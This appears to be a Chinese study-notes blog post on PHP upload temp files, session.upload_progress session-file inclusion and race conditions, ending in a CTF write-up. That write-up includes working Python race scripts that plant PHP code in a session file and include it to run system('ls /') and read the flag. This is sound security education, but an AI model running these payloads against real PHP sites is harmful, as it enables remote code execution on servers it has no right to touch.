---
title: "php的文件上传机制+SESSION文件包含+条件竞争"
capitalize_titles: false
date: 2026-12-17T09:25:58+08:00
draft: false
description: "从 PHP 文件上传机制到 SESSION 文件包含与条件竞争利用，附 [第五空间 2021]EasyCleanup 实例"
categories: ["学习笔记"]
tags: ["PHP", "文件上传", "文件包含", "条件竞争"]
---

前言：以下内容都是基于PHP的官方文档，所以我准备写一些质量比较高的文章，就像p神一样，他的文章质量就很高。

## php的文件上传机制

说session文件包含之前，我们应该先了解php的文件上传机制。

在php\.ini中，默认情况下：

![屏幕截图 2024\-12\-19 123823\.png](图片和附件/屏幕截图%202024-12-19%20123823.png)

file\_uploads是开启的，而file\_uploads决定是否允许HTTP文件上传；upload\_tmp\_dir默认情况下是未被指定的，upload\_tmp\_dir决定了上传文件时用于存储文件的临时目录，如果未指定，使用系统默认值。

如何上传文件了，在php的官方文档中是通过post方法上传文件的。

```HTML
<form enctype="multipart/form-data" action="__url__" method="POST">   
    <input name="uploadfile" type="file" />
    <input type="submit" value="Send File" />
</form>
```

\_\_url\_\_要替换为真实的php文件\(url页面为php的代码\)。**注意** ：必须要有enctype="multipart/form\-data"表单属性，没有的话文件就上传不了。

![屏幕截图 2024\-12\-19 135235\.png](图片和附件/屏幕截图%202024-12-19%20135235.png)

我们可以看出$\_FILES全局变量中包含了所有上传的文件信息。
下面环境是我在Windows系统下的phpstudy搭建的

```HTML
<!-- The data encoding type, enctype, MUST be specified as below -->
<form enctype="multipart/form-data" action="__url__" method="POST">
    <!-- MAX_FILE_SIZE must precede the file input field -->
    <input type="hidden" name="MAX_FILE_SIZE" value="30000" />
    <!-- Name of input element determines name in $_FILES array -->
    Send this file: <input name="userfile" type="file" />
    <input type="submit" value="Send File" />
</form>
<?php 
highlight_file(__FILE__);
print_r($_FILES);
?>
```

我们上传了一个文件。$\_FILES是一个数组，数组内包含了上传文件的一些信息。

![屏幕截图 2024\-12\-19 135928\.png](图片和附件/屏幕截图%202024-12-19%20135928.png)

userfile为文件上传字段的名称。

![屏幕截图 2024\-12\-19 140223\.png](图片和附件/屏幕截图%202024-12-19%20140223.png)

我们可以看到文件上传字段的名称为userfile。name为文件的原名称，type为文件的MIME类型，tmp\_name为文件被服务端临时储存的名字,error是上传文件相关的错误代码。size为上传文件的大小。我们可以看到windows系统下一般是储存在\\users\\32566\\AppData\\Local\\Temp\\目录下，文件名为php\+随机的数字字母\+\.tmp,随机的地方，位数不固定，一般都是4位或者3位。
下面是一个docker容器。

链接: https://pan\.baidu\.com/s/1qZmCPVg6EDQFaVS3s\_ccRw?pwd=gmbs 提取码: gmbs

index\.php里面的内容要更改以下，将表单的action属性要更改为你们的url网址。这个可以在虚拟机里面搭建。

```HTML
sudo docker build -t my-nginx-site .
```

```HTML
sudo docker run -d -p 8080:80 my-nginx-site
```

接下来就可以访问了。我们上传一个文件后就会出现如下内容，这个是在linux系统下，而临时文件一般储存在/tmp目录，临时文件名为php\+6位随机字母或者数字。

![屏幕截图 2024\-12\-19 144327\.png](图片和附件/屏幕截图%202024-12-19%20144327.png)

![屏幕截图 2024\-12\-19 145101\.png](图片和附件/屏幕截图%202024-12-19%20145101.png)

这一点非常重要，即使我们上传了文件，如果我们没有把文件移动到其它地方，该临时文件将在表单请求结束时被删除，这就是为啥ctfshow web 55要命令执行和文件上传同时进行了。当你上传文件后，再进行命令执行，命令执行并不会成功，这是因为上传上去的临时文件被删除了。

## session文件包含

让我先想想我该如何说了。

```PHP
<?php
session_start();  //先开启一个session会话。
$_SESSION['secret']='123456';
print_r($_SESSION)
?>
```

当我们在浏览器上访问该代码的时候，服务端会在/tmp目录下创建一个文件，文件名为sess\_\+PHPSESSID的值。

![屏幕截图 2024\-12\-19 161652\.png](图片和附件/屏幕截图%202024-12-19%20161652.png)

![屏幕截图 2024\-12\-19 161550\.png](图片和附件/屏幕截图%202024-12-19%20161550.png)

而里面的内容就是键名和键所对应的值的序列化。

![屏幕截图 2024\-12\-19 161720\.png](图片和附件/屏幕截图%202024-12-19%20161720.png)

我们阅读php官方的文档发现：

![屏幕截图 2024\-12\-19 162126\.png](图片和附件/屏幕截图%202024-12-19%20162126.png)

我们先看看session\.upload\_progress\.name和session\.upload\_progress\.prefix是啥吧！

![屏幕截图 2024\-12\-19 163638\.png](图片和附件/屏幕截图%202024-12-19%20163638.png)

`session.upload_progress.prefix`:用于`$_SESSION`上传进度键的前缀，这个键将会与`$_POST[ini_get("session.upload_progress.name")]`的值拼接起来，生成一个独一无二的索引，默认为`upload_progress_`。

`session.upload_progress.name`:用于在`$_SESSION`储存上传信息键的名字。参照`session.upload_progress.prefix`。假如`$_POST[ini_get("session.upload_progress.name")]`无法传递或者获取，上传过程将不会被记录。默认为`PHP_SESSION_UPLOAD_PROGRESS`。

当我们通过POST方法上传文件时，POST的一个键名与`session.upload_progress.name`的默认值相同，PHP检测到这种POST请求，它会在`$_SESSION`中添加一组数据，键名为`session.upload_progress.prefix`的默认值与`$_POST[ini_get("session.upload_progress.name")]`拼接在一起的值，比如我们上传的时候POST传参里面有这样的值：`PHP_SESSION_UPLOAD_PROGRESS=123`，当php检测到这个POST请求时，它会在session中添加一组数据，而键名就是`upload_progress_123`。我在上面定义了一个`$_SESSION['secret']='123456';` ，而里面的`secret`和`123456`被写入了`/tmp/sess_`的临时文件里面。所以如果我们通`$_POST[ini_get("session.upload_progress.name")]`传入恶意数据，比如`<?php phpinfo(); ?>`,也是可以被写入sess文件的。如果我们包含这个文件，就会产生意想不到的效果，就比如下面。

![屏幕截图 2024\-12\-19 172603\.png](图片和附件/屏幕截图%202024-12-19%20172603.png)

注意：**即使不开启session会话，我们也可以通过上传文件，并在cookie中传入PHPSESSID,也可以生成sess\_临时文件。** 

## 条件竞争

![屏幕截图 2024\-12\-20 083239\.png](图片和附件/屏幕截图%202024-12-20%20083239.png)

从官方文档里面我们可以看出，session\.upload\_progress\.cleanup默认是开启的；我们来看看这个配置项的功能吧！

![屏幕截图 2024\-12\-20 083503\.png](图片和附件/屏幕截图%202024-12-20%20083503.png)

当上传完毕后，就会立即清除上传进度信息。注意：**session\.upload\_progress\.enabled必须开着否则无法将上传进度信息写入$\_SESSION全局变量，也就无法写入sess\_临时文件里面。**

由于默认情况下session\.upload\_progress\.cleanup是开启的，在每一次上传完文件后，sess\_临时文件都会被清空，所以我们要一直上传文件，然后一直读取，直到包含sess临时文件才行。而这种并非是人力可以完成的，这就需要借助工具了。
我们通过一个题来看看吧！

## \[第五空间 2021\]EasyCleanup

```PHP
<?php 
if(!isset($_GET['mode'])){ 
    highlight_file(__file__); 
}else if($_GET['mode'] == "eval"){ 
    $shell = isset($_GET['shell']) ? $_GET['shell'] : 'phpinfo();'; 
    if(strlen($shell) > 15 | filter($shell) | checkNums($shell)) exit("hacker"); 
    eval($shell); 
} 


if(isset($_GET['file'])){ 
    if(strlen($_GET['file']) > 15 | filter($_GET['file'])) exit("hacker"); 
    include $_GET['file']; 
} 


function filter($var){ 
    $banned = ["while", "for", "\$_", "include", "env", "require", "?", ":", "^", "+", "-", "%", "*", "`"]; 

    foreach($banned as $ban){ 
        if(strstr($var, $ban)) return True; 
    } 

    return False; 
} 

function checkNums($var){ 
    $alphanum = 'abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ'; 
    $cnt = 0; 
    for($i = 0; $i < strlen($alphanum); $i++){ 
        for($j = 0; $j < strlen($var); $j++){ 
            if($var[$j] == $alphanum[$i]){ 
                $cnt += 1; 
                if($cnt > 8) return True; 
            } 
        } 
    } 
    return False; 
} 
?>
```

我们先看一看这两个自定义的函数

filter函数：定义了一个数组，数组里面有while for $\_ include env require ? : ^ \+ \- % \* \`；接着遍历数组；strstr是一个函数，用于查找$var中是否有$ban，如果有返回自$ban以后的字符串，如果没有返回false；而这里如果在$var里面找到$ban则会返回True，如果没有找到就会返回false。

checkNums函数：定义了一个字符串，字符串里面包含了\[a\-z\]\[0\-9\]\[A\-Z\]，定义了一个变量为整数0，双重for循环就是为了检查$var里面是否有字母数字。但只检查前8位，如果前8位都没有字母数字则会返回True，否则返回false。

我们接着看这两个if判断语句。

第一个if判断语句：假如mode不为空，mode==eval，会判断shell是否为空，如果为空，将phpinfo\(\)返回给$shell,接着判断shell的长度是否大于15，shell中是否有filter里面的关键字，shell中是否有checkNum里面的字母数字。如果不大于15，没有filter里面的关键字，无字母数字，将会返回false，执行eval。

第二个if判断语句：file要小于15，file中还要没有filter里面的关键字，才会进行include文件包含。

我先说说我的思路吧！
eval\(\),但是不能有字母数字，我第一下想到的是文件上传\+命令执行，但是它又把\-和?禁了，我们就无法准确的找到上传的php临时文件，最重要的是它还限制了shell的长度，所以这个思路我就打住了。禁的确实有些猛，可能也是为了不让非预期吧！

include\(\),限制了file,长度必须小于15，file里面不能有filter里面的关键字，这里的关键字限制并没有啥？主要是长度限制了，如果没有限制长度，我们可以试着进行日志包含。

![屏幕截图 2024\-12\-20 100156\.png](图片和附件/屏幕截图%202024-12-20%20100156.png)

从这里我们可以看出是Apache服务器，这里是2\.4\.7版本，一般在/var/log/Apache2/access\.log，应该是在这个目录，而nginx服务器，一般是在/var/log/nginx/access\.log，由于限制了字节长度，所以无法进行日志包含，远程文件包含也不行，php伪协议也不行，因为:被ban了，现在能想到的就是session文件包含。我们开始写python脚本。

```PHP
import requests
import threading

url='http://node4.anna.nssctf.cn:28141/'
data={'PHP_SESSION_UPLOAD_PROGRESS':'<?php echo "success"; ?>'}
cookie={'PHPSESSID':'12'}

def write():
    while True:
        rep=requests.post(url,data=data,files={'file':'file'},cookies=cookie)

def read():
    while True:
        rep=requests.post(url+'?file=/tmp/sess_12&mode=1')  #为啥要传mode了，为了更清晰的看到我想要看到的代码，随便传一个就可以，不要传eval就行。
        print(rep.text)

if __name__ == '__main__':
    for i in range(20):
        t=[threading.Thread(target=write),threading.Thread(target=read)]
        for j in t:
            j.start()
```

![屏幕截图 2024\-12\-20 103049\.png](图片和附件/屏幕截图%202024-12-20%20103049.png)

这就证明脚本没有啥问题，需要注意的是，此服务器有限制了不能访问的太快，会报错。马不好写，我们就直接执行命令吧！

```PHP
import requests
import threading

url='http://node4.anna.nssctf.cn:28141/'
data={'PHP_SESSION_UPLOAD_PROGRESS':'<?php echo "success"; system("ls");?>'}
cookie={'PHPSESSID':'12'}

def write():
    while True:
        rep=requests.post(url,data=data,files={'file':'file'},cookies=cookie)

def read():
    while True:
        rep=requests.post(url+'?file=/tmp/sess_12&mode=1')
        print(rep.text)

if __name__ == '__main__':
    for i in range(20):
        t=[threading.Thread(target=write),threading.Thread(target=read)]
        for j in t:
            j.start()
```

![屏幕截图 2024\-12\-20 104851\.png](图片和附件/屏幕截图%202024-12-20%20104851.png)

没有发现flag，我们接着访问/目录。

```PHP
import requests
import threading

url='http://node4.anna.nssctf.cn:28141/'
data={'PHP_SESSION_UPLOAD_PROGRESS':'<?php echo "success"; system("ls /");?>'}
cookie={'PHPSESSID':'12'}

def write():
    while True:
        rep=requests.post(url,data=data,files={'file':'file'},cookies=cookie)

def read():
    while True:
        rep=requests.post(url+'?file=/tmp/sess_12&mode=1')
        print(rep.text)

if __name__ == '__main__':
    for i in range(20):
        t=[threading.Thread(target=write),threading.Thread(target=read)]
        for j in t:
            j.start()
```

![屏幕截图 2024\-12\-20 105019\.png](图片和附件/屏幕截图%202024-12-20%20105019.png)

发现flag,直接读取。

```PHP
import requests
import threading

url='http://node4.anna.nssctf.cn:28141/'
data={'PHP_SESSION_UPLOAD_PROGRESS':'<?php echo "success"; system("cat /nssctfasdasdflag");?>'}
cookie={'PHPSESSID':'12'}

def write():
    while True:
        rep=requests.post(url,data=data,files={'file':'file'},cookies=cookie)

def read():
    while True:
        rep=requests.post(url+'?file=/tmp/sess_12&mode=1')
        print(rep.text)

if __name__ == '__main__':
    for i in range(20):
        t=[threading.Thread(target=write),threading.Thread(target=read)]
        for j in t:
            j.start()
```

![屏幕截图 2024\-12\-20 105245\.png](图片和附件/屏幕截图%202024-12-20%20105245.png)

也是成功拿到flag。写马我没有成功，可能没有写的权限吧，你们可以试一试。我后面又试了试，建议将线程弄多一些。



